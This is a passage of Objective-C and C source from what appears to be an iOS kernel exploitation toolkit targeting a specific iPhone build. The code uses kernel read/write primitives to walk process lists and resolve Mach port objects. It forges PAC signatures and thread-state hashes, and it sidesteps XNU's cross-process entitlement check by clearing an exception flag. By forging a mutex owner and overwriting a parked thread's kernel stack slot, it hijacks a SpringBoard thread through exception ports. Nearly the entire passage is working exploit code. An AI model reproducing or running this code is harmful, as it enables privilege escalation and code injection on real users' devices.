    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    uint64_t raw = 0;
    if (!wanted || !*wanted ||
        !RCRead64(o->allproc + slide, &raw, error,
                  @"allproc.lh_first")) return NO;
    uint64_t proc = RCPointerForAccess(raw);
    for (unsigned index = 0; index < 4096 && RCIsKernelPointer(proc);
         ++index) {
        char name[17] = {0};
        uint32_t pid = 0;
        if (!RCRead(proc + o->proc_name, name, sizeof(name) - 1, error,
                    @"proc.p_comm") ||
            !RCRead32(proc + o->proc_pid, &pid, error, @"proc.p_pid")) {
            return NO;
        }
        if (strncmp(name, wanted, sizeof(name) - 1) == 0) {
            *procOut = proc;
            if (pidOut) *pidOut = (pid_t)pid;
            return YES;
        }
        if (!RCRead64(proc + o->proc_list_next, &raw, error,
                      @"proc.p_list.le_next")) return NO;
        if (!raw) break;
        uint64_t next = RCPointerForAccess(raw);
        if (next == proc) break;
        proc = next;
    }
    if (error) *error = RCError(24, [NSString stringWithFormat:
        @"process %s was absent from allproc", wanted]);
    return NO;
}

static pid_t RCTargetPIDFromArguments(void) {
    int32_t overridePID = atomic_load(&gRCDuoTargetPIDOverride);
    if (overridePID > 1) return (pid_t)overridePID;
    NSArray<NSString *> *arguments = NSProcessInfo.processInfo.arguments;
    NSUInteger index = [arguments indexOfObject:@"--rc-target-pid"];
    if (index == NSNotFound || index + 1 >= arguments.count) return -1;
    NSInteger value = arguments[index + 1].integerValue;
    return value > 1 && value <= INT32_MAX ? (pid_t)value : -1;
}

static BOOL RCResolvePortKobject(uint64_t selfTask, mach_port_t name,
                                 uint64_t *threadOut, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    uint64_t space = 0;
    if (!RCReadPointer(selfTask + o->task_itk_space, &space, error,
                       @"task.itk_space")) return NO;
    uint64_t rawTable = 0;
    if (!RCRead64(space + o->ipc_space_table, &rawTable, error,
                  @"ipc_space.is_table")) return NO;
    uint64_t table = RCDecodeSMRPointer(rawTable);
    if (!RCIsKernelPointer(table)) {
        if (error) *error = RCError(28, @"invalid decoded IPC table");
        return NO;
    }
    uint64_t entry = table + ((uint64_t)name >> 8) * o->ipc_entry_size;
    uint64_t port = 0;
    if (!RCReadPointer(entry + o->ipc_entry_object, &port, error,
                       @"ipc_entry.ie_object")) return NO;
    uint64_t rawKobject = 0;
    if (!RCRead64(port + o->ipc_port_kobject, &rawKobject, error,
                  @"ipc_port.ip_kobject")) return NO;
    uint64_t thread = RCPointerForAccess(rawKobject);
    if (!RCIsKernelPointer(thread)) {
        if (error) *error = RCError(29, @"invalid thread kobject");
        return NO;
    }
    *threadOut = thread;
    return YES;
}

static mach_port_t RCCreateExceptionPort(NSError **error) {
    mach_port_options_t options = {0};
    options.flags = MPO_INSERT_SEND_RIGHT | MPO_EXCEPTION_PORT;
    mach_port_t port = MACH_PORT_NULL;
    kern_return_t kr = mach_port_construct(mach_task_self(), &options, 0,
                                           &port);
    if (kr != KERN_SUCCESS && error) {
        *error = RCError(30, [NSString stringWithFormat:
            @"mach_port_construct failed: 0x%x", kr]);
    }
    return kr == KERN_SUCCESS ? port : MACH_PORT_NULL;
}

static void RCDestroyPort(mach_port_t port) {
    if (MACH_PORT_VALID(port)) mach_port_destroy(mach_task_self(), port);
}

static BOOL RCWaitException(mach_port_t port, RCDuoExceptionMessage *message,
                            mach_msg_timeout_t timeout, NSError **error,
                            NSString *label) {
    memset(message, 0, sizeof(*message));
    mach_msg_option_t options = MACH_RCV_MSG;
    if (timeout != MACH_MSG_TIMEOUT_NONE) options |= MACH_RCV_TIMEOUT;
    kern_return_t kr = mach_msg(&message->head,
        options, 0, sizeof(*message), port, timeout,
        MACH_PORT_NULL);
    if (kr == KERN_SUCCESS) return YES;
    if (error) *error = RCError(31, [NSString stringWithFormat:
        @"%@ exception wait failed: 0x%x", label, kr]);
    return NO;
}

static BOOL RCReplyException(RCDuoExceptionMessage *message,
                             const RCDuoThreadState *state,
                             NSError **error, NSString *label) {
    RCDuoExceptionReply reply = {0};
    reply.head.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_MOVE_SEND_ONCE, 0);
    reply.head.msgh_size = sizeof(reply);
    reply.head.msgh_remote_port = message->head.msgh_remote_port;
    reply.head.msgh_id = message->head.msgh_id + 100;
    reply.ndr = message->ndr;
    reply.flavor = ARM_THREAD_STATE64;
    reply.newStateCount = ARM_THREAD_STATE64_COUNT;
    reply.state = *state;
    kern_return_t kr = mach_msg(&reply.head, MACH_SEND_MSG, sizeof(reply), 0,
                                MACH_PORT_NULL, MACH_MSG_TIMEOUT_NONE,
                                MACH_PORT_NULL);
    if (kr == KERN_SUCCESS) return YES;
    if (error) *error = RCError(32, [NSString stringWithFormat:
        @"%@ exception reply failed: 0x%x", label, kr]);
    return NO;
}

static const mach_msg_timeout_t kRCDuoExceptionWaitTimeoutMs = 180000;

static BOOL RCWaitExceptionLogged(mach_port_t port,
                                  RCDuoExceptionMessage *message,
                                  mach_msg_timeout_t timeout,
                                  NSError **error, NSString *label,
                                  krw_log_block_t logger) {
    RCLog(logger, @"RC DUO WAIT begin label=%@ timeout_ms=%u",
          label, (unsigned)timeout);
    if (!RCWaitException(port, message, timeout, error, label)) {
        RCLog(logger, @"RC DUO WAIT fail label=%@ timeout_ms=%u error=%@",
              label, (unsigned)timeout,
              (error && *error) ? (*error).localizedDescription : @"unknown");
        return NO;
    }
    RCLog(logger,
          @"RC DUO WAIT done label=%@ exception=%u code0=0x%016llx code_count=%u",
          label, message->exception,
          message->codeCount ? message->code[0] : 0, message->codeCount);
    return YES;
}

static BOOL RCReadSavedStateSparse(uint64_t kernelThread,
                                   uint64_t *savedStateAddress,
                                   RCDuoSavedStateHead *head,
                                   RCDuoSavedStateTail *tail,
                                   NSError **error, NSString *label) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    uint64_t address = 0;
    if (!RCReadPointer(kernelThread + o->thread_machine_user_state,
                       &address, error,
                       [label stringByAppendingString:@" pointer"]) ||
        !RCRead(address, head, sizeof(*head), error,
                [label stringByAppendingString:@" head"]) ||
        !RCRead(address + offsetof(RCDuoSavedState64, x[28]),
                tail, sizeof(*tail), error,
                [label stringByAppendingString:@" tail"])) {
        return NO;
    }
    if (head->flavor != 0x15) {
        if (error) *error = RCError(94, [NSString stringWithFormat:
            @"%@ had saved-state flavor 0x%x at 0x%016llx",
            label, head->flavor, address]);
        return NO;
    }
    *savedStateAddress = address;
    return YES;
}

static BOOL RCExceptionIsInjectedGuard(const RCDuoExceptionMessage *message,
                                       uint64_t guardCode) {
    if (!message || message->exception != EXC_GUARD ||
        message->codeCount < 1) return NO;
    uint64_t observed = message->code[0];
    return observed == guardCode ||
        ((observed >> 61) == GUARD_TYPE_MACH_PORT &&
         (observed & UINT64_C(0xffffffff)) == UINT64_C(0xf503));
}

__attribute__((naked, noinline))
static void RCDuoPACPairGadget(void) {
    __asm__ volatile(
        ".long 0xdac10230\n" /* pacia x16, x17 */
        ".long 0xdac102b4\n" /* pacia x20, x21 */
        "str x16, [x22]\n"
        "str x20, [x22, #8]\n"
        ".long 0xaa1003e0\n" /* mov x0, x16 */
        "ret\n");
}

__attribute__((naked, noinline))
static void RCDuoPACReturnTrap(void) {
    __asm__ volatile(
        "mov x9, #0x401\n"
        "ldr x9, [x9]\n"
        "brk #0\n");
}

static uint64_t RCLocalPACIA(uint64_t value, uint64_t modifier) {
    uint64_t result = value & kDuoUserVAMask;
    __asm__ volatile(
        "mov x16, %[value]\n"
        "mov x17, %[modifier]\n"
        ".long 0xdac10230\n"
        "mov %[value], x16\n"
        : [value] "+r"(result)
        : [modifier] "r"(modifier)
        : "x16", "x17");
    return result;
}

static BOOL RCDyldSlideForAddress(const void *address, intptr_t *slideOut) {
    if (!address || !slideOut) return NO;
    Dl_info info = {0};
    if (dladdr(address, &info) == 0 || !info.dli_fbase) return NO;
    uint32_t imageCount = _dyld_image_count();
    for (uint32_t index = 0; index < imageCount; ++index) {
        if ((const void *)_dyld_get_image_header(index) == info.dli_fbase) {
            *slideOut = _dyld_get_image_vmaddr_slide(index);
            return YES;
        }
    }
    return NO;
}

/* Mirror the exact ml_sign_thread_state chain at 0xfffffe000ab85858.
 * The raw PACGA encoding is `pacga x16, x16, x17`. The kernel sequence and
 * bytes were checked in the iPhone19,4 / 24A94425 full-fileset IDA database:
 * 0xfffffe000ab85868 11ec7cd3 through
 * 0xfffffe000ab858a4 019400f9. */
static uint64_t RCLocalPACGA(uint64_t value, uint64_t modifier) {
    uint64_t result = value;
    __asm__ volatile(
        "mov x16, %[value]\n"
        "mov x17, %[modifier]\n"
        ".long 0x9ad13210\n"
        "mov %[value], x16\n"
        : [value] "+r"(result)
        : [modifier] "r"(modifier)
        : "x16", "x17");
    return result;
}

static uint64_t RCComputeThreadStateJOPHash(
    const RCDuoJOPHashInputs *inputs) {
    uint64_t cpsr = inputs->cpsr;
    if ((cpsr & UINT64_C(0xc)) == 0)
        cpsr &= ~UINT64_C(0x20000000);

    uint64_t chain = RCLocalPACGA(
        (inputs->savedState << 4) | UINT64_C(2), inputs->pc);
    uint64_t binding = inputs->pc << 2;
    binding = (binding & ~UINT64_C(3)) | ((cpsr >> 2) & 3);
    binding = (binding << 3) | UINT64_C(2);

    chain = (chain & UINT64_C(0xffffffff00000000)) |
        (binding & UINT64_C(0xffffffff));
    chain = RCLocalPACGA(chain, cpsr);
    chain = (chain & UINT64_C(0xffffffff00000000)) |
        (binding & UINT64_C(0xffffffff));
    chain = RCLocalPACGA(chain, inputs->lr);
    chain = (chain & UINT64_C(0xffffffff00000000)) |
        (binding & UINT64_C(0xffffffff));
    chain = RCLocalPACGA(chain, inputs->x16);
    chain = (chain & UINT64_C(0xffffffff00000000)) |
        (binding & UINT64_C(0xffffffff));
    return RCLocalPACGA(chain, inputs->x17);
}

static BOOL krw_duo_pac_self_test(uint64_t *signedValue, NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported()) {
        if (error) *error = RCError(1,
            @"RemoteCall PAC self-test requires an exact supported x1 build");
        return NO;
    }
    uint64_t value = UINT64_C(0x401);
    uint64_t signedPointer = RCLocalPACIA(
        value, UINT64_C(0x7481000000000000));
    if (signedValue) *signedValue = signedPointer;
    if ((signedPointer & kDuoUserVAMask) == value &&
        signedPointer != value) return YES;
    if (error) *error = RCError(69, [NSString stringWithFormat:
        @"PACIA produced no signature in this process: 0x%016llx",
        signedPointer]);
    return NO;
}

static uint64_t RCBlendDiscriminator(uint32_t flags,
                                     uint64_t discriminator);

static BOOL RCSetThreadState(mach_port_t machThread, uint64_t kernelThread,
                             RCDuoThreadState *state, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    uint64_t options = 0;
    if (!RCReadSessionBegin(error, @"helper options")) return NO;
    BOOL optionsRead = RCRead64(kernelThread + o->thread_options, &options,
                                error, @"helper thread options");
    NSError *sessionError = nil;
    BOOL sessionEnded = RCReadSessionEnd(&sessionError, @"helper options");
    if (!optionsRead) return NO;
    if (!sessionEnded) {
        if (error) *error = sessionError;
        return NO;
    }
    uint64_t marked = options | RCThreadInMachException;
    if (!RCWrite64(kernelThread + o->thread_options, marked, error,
                   @"helper TH_IN_MACH_EXCEPTION")) return NO;
    kern_return_t kr = thread_set_state(machThread, ARM_THREAD_STATE64,
        (thread_state_t)state, ARM_THREAD_STATE64_COUNT);
    NSError *restoreError = nil;
    BOOL restored = RCWrite64(kernelThread + o->thread_options, options,
                              &restoreError, @"helper thread options restore");
    if (kr != KERN_SUCCESS) {
        if (error) *error = RCError(33, [NSString stringWithFormat:
            @"thread_set_state failed: 0x%x", kr]);
        return NO;
    }
    if (!restored) {
        if (error) *error = restoreError;
        return NO;
    }
    return YES;
}

/*
 * exception_deliver() marks the target TH_IN_MACH_EXCEPTION before invoking a
 * state-style handler.  On 24A94425, thread_set_state_allowed() applies the
 * cross-process entitlement policy only while that bit is set.  Clearing it
 * immediately before the reply takes the normal no-entitlement exception
 * return path, where XNU authenticates the supplied user pointers and signs
 * the resulting arm_saved_state itself.  exception_deliver() clears the same
 * bit again after the reply, so restoring the pre-exception options qword is
 * also the kernel's eventual steady state.
 *
 * The exact branch was verified in the iPhone19,4 / 24A94425 kernel at
 * 0xfffffe000ac6149c..0xfffffe000ac614a4.  Keep the write last, drain the
 * carrier, and reply immediately; no target state read is needed here.
 */
static BOOL RCPrepareCrossProcessExceptionReply(
    uint64_t kernelThread, uint64_t originalOptions,
    NSString *phase, krw_log_block_t logger, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    if (originalOptions & RCThreadInMachException) {
        if (error) *error = RCError(109,
            @"target was already handling a Mach exception before arming");
        return NO;
    }
    if (!RCWrite64(kernelThread + o->thread_options, originalOptions,
                   error, [phase stringByAppendingString:
                       @" TH_IN_MACH_EXCEPTION clear"]) ||
        !RCQuiesceTransport(180000, logger, error,
                            [@"state-reply-" stringByAppendingString:phase])) {
        return NO;
    }
    RCLog(logger,
        @"RC DUO STATE_REPLY phase=%@ policy=mach-exception-bit-clear options=0x%016llx",
        phase, originalOptions);
    return YES;
}

/*
 * Kolbicz Cyanide's TRO dance, specialized for iPhone19,4 / 24A94425.
 * XNU signs the exception-action pointer for the real thread; we never copy
 * the PAC-bound pointer between thread_ro allocations.
 */
static BOOL RCSetExceptionPortWithTRODance(
    uint64_t selfTask, uint64_t targetTask,
    uint64_t targetThread, uint64_t targetTro, uint32_t targetCtid,
    mach_port_t dummyThreadMach, uint64_t dummyThread, uint64_t dummyTro,
    exception_mask_t masks, mach_port_t exceptionPort,
    exception_behavior_t behavior, thread_state_flavor_t flavor,
    const RCDuoTROPostWakePlan *postWake,
    BOOL *actionsMayBeInstalled, BOOL *dummyMutexSafe,
    BOOL *helperReleased,
    krw_log_block_t logger, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    pthread_t helperPthread = NULL;
    mach_port_t helperMach = MACH_PORT_NULL;
    uint64_t helperThread = 0;
    pthread_t wakePthread = NULL;
    mach_port_t wakeMach = MACH_PORT_NULL;
    uint64_t wakeThread = 0;
    RCDuoMutexWakeContext *wakeContext = NULL;
    uint32_t ownerCtid = 0;
    BOOL helperResumed = NO;
    BOOL wakeThreadReleased = NO;
    BOOL dummyLocked = NO;
    BOOL readSessionOpen = NO;
    BOOL success = NO;

    if (actionsMayBeInstalled) *actionsMayBeInstalled = NO;
    if (dummyMutexSafe) *dummyMutexSafe = YES;
    if (helperReleased) *helperReleased = NO;

    void *setPorts = dlsym(RTLD_DEFAULT, "thread_set_exception_ports");
    if (!setPorts) {
        if (error) *error = RCError(47,
            @"missing thread_set_exception_ports symbol");
        goto cleanup;
    }
    atomic_store_explicit(&gRCDuoHelperExited, 0, memory_order_relaxed);
    atomic_store_explicit(&gRCDuoHelperResult, KERN_FAILURE,
                          memory_order_relaxed);
    int createError = pthread_create_suspended_np(
        &helperPthread, NULL, (void *(*)(void *))setPorts, NULL);
    if (createError != 0 || !helperPthread) {
        if (error) *error = RCError(48, [NSString stringWithFormat:
            @"TRO helper pthread_create_suspended_np failed: %d",
            createError]);
        goto cleanup;
    }
    helperMach = pthread_mach_thread_np(helperPthread);
    if (!MACH_PORT_VALID(helperMach) ||
        !RCReadSessionBegin(error, @"TRO helper resolution")) {
        goto cleanup;
    }
    readSessionOpen = YES;
    if (!RCResolvePortKobject(selfTask, helperMach, &helperThread, error))
        goto cleanup;
    if (!RCReadSessionEnd(error, @"TRO helper resolution")) goto cleanup;
    readSessionOpen = NO;
    uint64_t dummyMutex = 0;

    RCDuoThreadState state = {0};
    mach_msg_type_number_t count = ARM_THREAD_STATE64_COUNT;
    kern_return_t kr = thread_get_state(helperMach, ARM_THREAD_STATE64,
        (thread_state_t)&state, &count);
    if (kr != KERN_SUCCESS) {
        if (error) *error = RCError(49, [NSString stringWithFormat:
            @"TRO helper thread_get_state failed: 0x%x", kr]);
        goto cleanup;
    }
    // arm_thread_state64_set_*_fptr applies the state flag's user
    // diversifier and authenticates the source function pointer before
    // resigning it for the thread state. The old hand-built modifier did
    // neither: run 46 died at the helper PC with CODESIGNING Invalid Page.
    _Static_assert(sizeof(arm_thread_state64_t) == sizeof(RCDuoThreadState),
                   "unexpected public thread-state layout");
    arm_thread_state64_t signedState = {0};
    memcpy(&signedState, &state, sizeof(state));
    arm_thread_state64_set_pc_fptr(signedState, setPorts);
    arm_thread_state64_set_lr_fptr(signedState,
        (void (*)(void *))RCDuoHelperExitTrampoline);
    memcpy(&state, &signedState, sizeof(state));
    state.x[0] = dummyThreadMach;
    state.x[1] = masks;
    state.x[2] = exceptionPort;
    state.x[3] = behavior;
    state.x[4] = flavor;
    if (!RCSetThreadState(helperMach, helperThread, &state, error)) {
        goto cleanup;
    }
    RCLog(logger, @"RC DUO ARM HELPER prepared=0x%016llx dummy=0x%016llx",
          helperThread, dummyThread);
    if ([NSProcessInfo.processInfo.arguments
            containsObject:@"--rc-helper-call-preflight"]) {
        // Exercise the signed helper invocation without forging a mutex
        // owner. This distinguishes a quick Mach return from a bad stack
        // offset in the later parked-helper test.
        kr = thread_resume(helperMach);
        if (kr != KERN_SUCCESS) {
            if (error) *error = RCError(81, [NSString stringWithFormat:
                @"helper preflight resume failed: 0x%x", kr]);
            goto cleanup;
        }
        helperResumed = YES;
        for (unsigned tick = 0; tick < 500; ++tick) {
            if (atomic_load_explicit(&gRCDuoHelperExited,
                                     memory_order_acquire)) break;
            usleep(10000);
        }
        int helperResult = atomic_load_explicit(&gRCDuoHelperResult,
                                               memory_order_relaxed);
        BOOL helperExited = atomic_load_explicit(&gRCDuoHelperExited,
                                                memory_order_acquire);
        if (helperReleased) *helperReleased = helperExited;
        RCLog(logger,
            @"RC DUO HELPER_CALL_PREFLIGHT exited=%d result=0x%x",
            helperExited, helperResult);
        success = helperExited && helperResult == KERN_SUCCESS;
        if (!success && error) *error = RCError(82,
            @"signed helper call did not return KERN_SUCCESS");
        goto cleanup;
    }
    wakeContext = calloc(1, sizeof(*wakeContext));
    if (!wakeContext) {
        if (error) *error = RCError(49,
            @"could not allocate dedicated mutex wake context");
        goto cleanup;
    }
    wakeContext->dummyThread = dummyThreadMach;
    wakeContext->exceptionPort = exceptionPort;
    int wakeCreateError = pthread_create(
        &wakePthread, NULL, RCDuoMutexWakeThread, wakeContext);
    if (wakeCreateError != 0 || !wakePthread) {
        if (error) *error = RCError(49, [NSString stringWithFormat:
            @"dedicated mutex wake pthread_create failed: %d",
            wakeCreateError]);
        goto cleanup;
    }
    for (unsigned tick = 0; tick < 200; ++tick) {
        if (atomic_load_explicit(&wakeContext->phase,
                                 memory_order_acquire) ==
            RCDuoMutexWakeReady) break;
        usleep(10000);
    }
    wakeMach = atomic_load_explicit(&wakeContext->threadPort,
                                    memory_order_acquire);
    if (!MACH_PORT_VALID(wakeMach) ||
        atomic_load_explicit(&wakeContext->phase, memory_order_acquire) !=
            RCDuoMutexWakeReady ||
        !RCReadSessionBegin(error, @"TRO wake resolution")) {
        if (error && !*error) *error = RCError(49,
            @"dedicated mutex wake thread did not become ready");
        goto cleanup;
    }
    readSessionOpen = YES;
    if (!RCResolvePortKobject(selfTask, wakeMach, &wakeThread, error) ||
        !RCRead32(wakeThread + o->thread_ctid, &ownerCtid, error,
                  @"dedicated mutex-wake owner ctid") ||
        !RCRead64(dummyThread + o->thread_mutex_lck_mtx_data,
                  &dummyMutex, error, @"initial dummy TRO mutex")) {
        if (error && !*error) *error = RCError(49,
            @"dedicated mutex wake thread did not become ready");
        goto cleanup;
    }
    if (!RCReadSessionEnd(error, @"TRO wake resolution")) goto cleanup;
    readSessionOpen = NO;
    if (ownerCtid == 0 || ownerCtid >= UINT32_C(0x40000000)) {
        if (error) *error = RCError(49, [NSString stringWithFormat:
            @"wake owner CTID 0x%x does not satisfy max-store ordering",
            ownerCtid]);
        goto cleanup;
    }
    if (dummyMutex != 0) {
        if (error) *error = RCError(49, [NSString stringWithFormat:
            @"dummy TRO mutex was not initially clear: 0x%016llx",
            dummyMutex]);
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO ARM owner=dedicated-wake-thread thread=0x%016llx ctid=0x%x rpc_thread_separated=1",
        wakeThread, ownerCtid);
    // Once the owner field may have changed, no Mach operation may target the
    // dummy until the ownerless handoff has been proved by readback. The
    // dedicated wake owner remains in a syscall-free user loop while the
    // controller receives the worker completion, then that same owner issues
    // the real lock/unlock wake. Run 64 proved that the receiving controller
    // thread itself cannot safely be the forged owner.
    if (dummyMutexSafe) *dummyMutexSafe = NO;
    RCLog(logger,
        @"RC DUO IO phase=owner-store state=begin address=0x%016llx owner=0x%x",
        dummyThread + o->thread_mutex_lck_mtx_data, ownerCtid);
    if (gRCDuoWorkerIO) {
        // The controller may be unable to issue a socket request while its
        // helper owns this lock. Queue every dependent read and write first.
        RCDuoTROPlan plan = {
            .helperThread = helperThread,
            .dummyThread = dummyThread,
            .dummyTro = dummyTro,
            .targetTro = targetTro,
            .masks = masks,
            .dummyMutex = dummyThread + o->thread_mutex_lck_mtx_data,
            .ownerCtid = ownerCtid,
            .behavior = behavior,
            .flavor = flavor,
        };
        if (postWake) plan.postWake = *postWake;
        if (!RCDuoWorkerIOTROBegin(gRCDuoWorkerIO, &plan, error))
            goto cleanup;
        RCLog(logger, @"RC DUO IO phase=owner-store state=done mode=queued-worker");
        kr = thread_resume(helperMach);
        if (kr != KERN_SUCCESS) {
            if (error) *error = RCError(50, [NSString stringWithFormat:
                @"TRO helper thread_resume failed: 0x%x", kr]);
            goto cleanup;
        }
        helperResumed = YES;
        RCDuoTROResult workerResult = {0};
        BOOL scriptPassed = RCDuoWorkerIOTROFinish(
            gRCDuoWorkerIO, &workerResult, error);
        BOOL ownerless = (workerResult.flags & RCDuoTROResultOwnerless) != 0;
        BOOL quiesced = (workerResult.flags & RCDuoTROResultQuiesced) != 0;
        if (!ownerless || !quiesced) goto cleanup;
        if (dummyMutexSafe) *dummyMutexSafe = YES;
        if (actionsMayBeInstalled)
            *actionsMayBeInstalled =
                (workerResult.flags & RCDuoTROResultRetargetAttempted) != 0;
        RCLog(logger,
            @"RC DUO ARM method=queued-worker-tro script_pass=%d flags=0x%x sp=0x%016llx slot=0x%016llx mask=0x%016llx port=0x%x",
            scriptPassed, workerResult.flags,
            workerResult.kernelSP, workerResult.troSlot,
            workerResult.savedMask, exceptionPort);
        // Waking the dummy also releases a helper whose stack signature did
        // not match. Its exception action then stays on the owned dummy. The
        // dedicated thread must perform this operation because it is also the
        // forged owner recorded as the turnstile inheritor.
        if (!RCDuoIssueMutexWake(wakeContext, &wakeThreadReleased,
                                 logger, error)) {
            if (dummyMutexSafe) *dummyMutexSafe = NO;
            goto cleanup;
        }
        unsigned waitTicks = 0;
        unsigned wakeRetries = 0;
        for (; waitTicks < 500; ++waitTicks) {
            if (atomic_load_explicit(&gRCDuoHelperExited,
                                     memory_order_acquire)) break;
            /* The exact ownerless store can land just before the blocked
             * helper finishes enqueuing on the mutex.  A successful first
             * zero-mask call then has no waiter to wake.  Once ownerless and
             * quiesced are proved above, repeat the same ordinary kernel
             * lock/unlock at one-second boundaries.  Never trigger the target
             * AST until the helper's real return trampoline reports success. */
            if (waitTicks != 0 && (waitTicks % 100) == 0 &&
                wakeRetries < 3) {
                ++wakeRetries;
                kern_return_t retryKR = thread_set_exception_ports(
                    dummyThreadMach, 0, exceptionPort, behavior, flavor);
                RCLog(logger,
                    @"RC DUO IO phase=helper-wake-retry attempt=%u result=0x%x",
                    wakeRetries, retryKR);
                if (retryKR != KERN_SUCCESS) break;
            }
            usleep(10000);
        }
        int helperResult = atomic_load_explicit(&gRCDuoHelperResult,
                                               memory_order_relaxed);
        BOOL helperExited = atomic_load_explicit(&gRCDuoHelperExited,
                                                memory_order_acquire);
        if (helperReleased) *helperReleased = helperExited;
        if (!helperExited || helperResult != KERN_SUCCESS) {
            if (error) *error = RCError(54, [NSString stringWithFormat:
                @"queued TRO helper failed to return: exited=%d result=0x%x wake_retries=%u",
                helperExited, helperResult, wakeRetries]);
            goto cleanup;
        }
        if (!scriptPassed) {
            RCLog(logger,
                @"RC DUO ARM RECOVERED helper_result=0x0 phase=%u flags=0x%x",
                workerResult.phase, workerResult.flags);
            goto cleanup;
        }
        if (postWake &&
            !RCDuoWorkerIOTROTrigger(gRCDuoWorkerIO, error)) {
            goto cleanup;
        }
        RCLog(logger,
            @"RC DUO ARM COMPLETE helper_result=0x0 mode=queued-worker wait_ms=%u post_wake_triggered=%d",
            waitTicks * 10, postWake != NULL);
        success = YES;
        goto cleanup;
    }
    if (!RCWriteMonotonicMax64(
            dummyThread + o->thread_mutex_lck_mtx_data, ownerCtid, error,
            @"dummy TRO lock owner")) goto cleanup;
    dummyLocked = YES;
    RCLog(logger, @"RC DUO IO phase=owner-store state=done");

    kr = thread_resume(helperMach);
    if (kr != KERN_SUCCESS) {
        if (error) *error = RCError(50, [NSString stringWithFormat:
            @"TRO helper thread_resume failed: 0x%x", kr]);
        goto cleanup;
    }
    helperResumed = YES;
    usleep(20000);

    uint64_t kstackAllocation = 0;
    uint64_t kernelSP = 0;
    uint64_t savedTro = 0;
    uint64_t savedMask = 0;
    RCLog(logger, @"RC DUO IO phase=helper-kstack state=begin");
    if (!RCReadPointer(helperThread + o->thread_machine_kstackptr,
                       &kstackAllocation, error, @"TRO helper kstack") ||
        !RCRead64(kstackAllocation + o->arm_kernel_saved_state_sp,
                  &kernelSP, error, @"TRO helper saved SP") ||
        !RCIsKernelPointer(kernelSP)) {
        if (error && !*error) *error = RCError(51,
            @"TRO helper saved SP was not a kernel pointer");
        goto cleanup;
    }
    RCLog(logger, @"RC DUO IO phase=helper-kstack state=done");
    kernelSP = RCPointerForAccess(kernelSP);
    RCLog(logger, @"RC DUO ARM PARKED kstack=0x%016llx sp=0x%016llx",
          kstackAllocation, kernelSP);
    uint64_t troSlot = kernelSP + kDuoTROStackSlotFromKernelSP;
    uint64_t maskSlot = kernelSP + kDuoTROMaskFromKernelSP;
    RCLog(logger,
        @"RC DUO IO phase=stack-signature state=begin tro_slot=0x%016llx mask_slot=0x%016llx",
        troSlot, maskSlot);
    if (!RCRead64(troSlot, &savedTro, error, @"TRO helper saved X27") ||
        !RCRead64(maskSlot, &savedMask, error, @"TRO helper saved mask")) {
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO IO phase=stack-signature state=done tro=0x%016llx mask=0x%llx",
        savedTro, savedMask);
    if (savedTro != dummyTro || savedMask != (uint64_t)masks) {
        if (error) *error = RCError(52, [NSString stringWithFormat:
            @"TRO stack signature mismatch: tro=0x%016llx mask=0x%llx",
            savedTro, savedMask]);
        goto cleanup;
    }
    // The target is SpringBoard's oldest/list-head thread and its TRO owner,
    // task, predecessor, CTID, PAC keys, and injection fields were snapshotted
    // before this helper was created.  Do not re-read target objects while the
    // dummy mutex is forged: one Duo qword read expands to dozens of ANE model
    // loads, and run 9's three-read recheck starved watchdogd for 94 seconds.
    // Cyanide likewise consumes the captured TRO without dereferencing it after
    // the helper is parked.
    RCLog(logger,
        @"RC DUO IO phase=target-recheck state=skipped reason=prevalidated-oldest ctid=0x%x",
        targetCtid);
    RCLog(logger,
        @"RC DUO IO phase=retarget-exact state=begin slot=0x%016llx from=0x%016llx to=0x%016llx",
        troSlot, savedTro, targetTro);
    if (actionsMayBeInstalled) *actionsMayBeInstalled = YES;
    // The helper cannot consume saved X27 while it is blocked on the forged
    // mutex.  An exact qword store is therefore safe here and removes the
    // allocator-address ordering lottery imposed by H18's max carrier.
    if (!RCWrite64(troSlot, targetTro, error,
                   @"TRO helper stack retarget")) goto cleanup;
    RCLog(logger, @"RC DUO IO phase=retarget-exact state=issued");
    uint64_t retargetedTro = 0;
    RCLog(logger, @"RC DUO IO phase=retarget-readback state=begin");
    if (!RCRead64(troSlot, &retargetedTro, error,
                  @"TRO helper stack retarget readback") ||
        retargetedTro != targetTro) {
        if (error && !*error) *error = RCError(53, [NSString stringWithFormat:
            @"TRO retarget readback mismatch: got=0x%016llx expected=0x%016llx",
            retargetedTro, targetTro]);
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO IO phase=retarget-readback state=done value=0x%016llx",
        retargetedTro);
    success = YES;
    RCLog(logger,
        @"RC DUO ARM method=cyanide-tro slot=0x%016llx sp=0x%016llx mask=0x%llx port=0x%x",
        troSlot, kernelSP, (uint64_t)masks, exceptionPort);

cleanup:
    if (readSessionOpen) {
        NSError *sessionError = nil;
        if (!RCReadSessionEnd(&sessionError, @"TRO setup cleanup")) {
            success = NO;
            if (error && !*error) *error = sessionError;
        }
        readSessionOpen = NO;
    }
    if (dummyLocked) {
        NSError *unlockError = nil;
        uint64_t mutexAddress =
            dummyThread + o->thread_mutex_lck_mtx_data;
        uint64_t handoffValue = helperResumed
            ? UINT64_C(0x0000000040000000) : 0;
        BOOL handoffReady = YES;
        RCLog(logger,
            @"RC DUO IO phase=mutex-unlock state=begin address=0x%016llx",
            mutexAddress);
        if (helperResumed) {
            uint64_t liveMutex = 0;
            BOOL observedParkedState = NO;
            for (unsigned attempt = 1; attempt <= 3; ++attempt) {
                NSError *attemptError = nil;
                if (RCRead64(mutexAddress, &liveMutex, &attemptError,
                             @"dummy TRO live mutex")) {
                    uint32_t state = (uint32_t)liveMutex;
                    uint32_t owner = state & UINT32_C(0x0fffffff);
                    uint32_t flags = state & UINT32_C(0xf0000000);
                    uint32_t tails = (uint32_t)(liveMutex >> 32);
                    if (owner == ownerCtid &&
                        flags == UINT32_C(0x40000000) && tails == 0) {
                        observedParkedState = YES;
